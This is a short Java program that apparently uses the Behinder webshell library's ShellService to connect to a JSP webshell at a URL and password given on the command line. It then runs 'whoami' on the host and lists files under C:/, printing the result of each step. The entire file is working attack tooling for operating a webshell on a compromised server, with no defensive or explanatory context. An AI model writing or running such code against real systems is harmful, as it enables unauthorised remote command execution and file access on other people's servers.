import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

public class WireJsp5 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "jsp");
        sh.put("password", a[1]);
        sh.put("transProtocolId", 41);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        System.out.println("[1] doConnect = " + svc.doConnect());
        JSONObject r = svc.runCmd("whoami", "C:/");
        System.out.println("[2] runCmd: status=" + r.optString("status")
                + " msg=[" + r.optString("msg").trim().replace("\r", "") + "]");
        JSONObject f = svc.listFiles("C:/");
        System.out.println("[3] listFiles status=" + f.optString("status")
                + " len=" + f.optString("msg").length());
    }
}
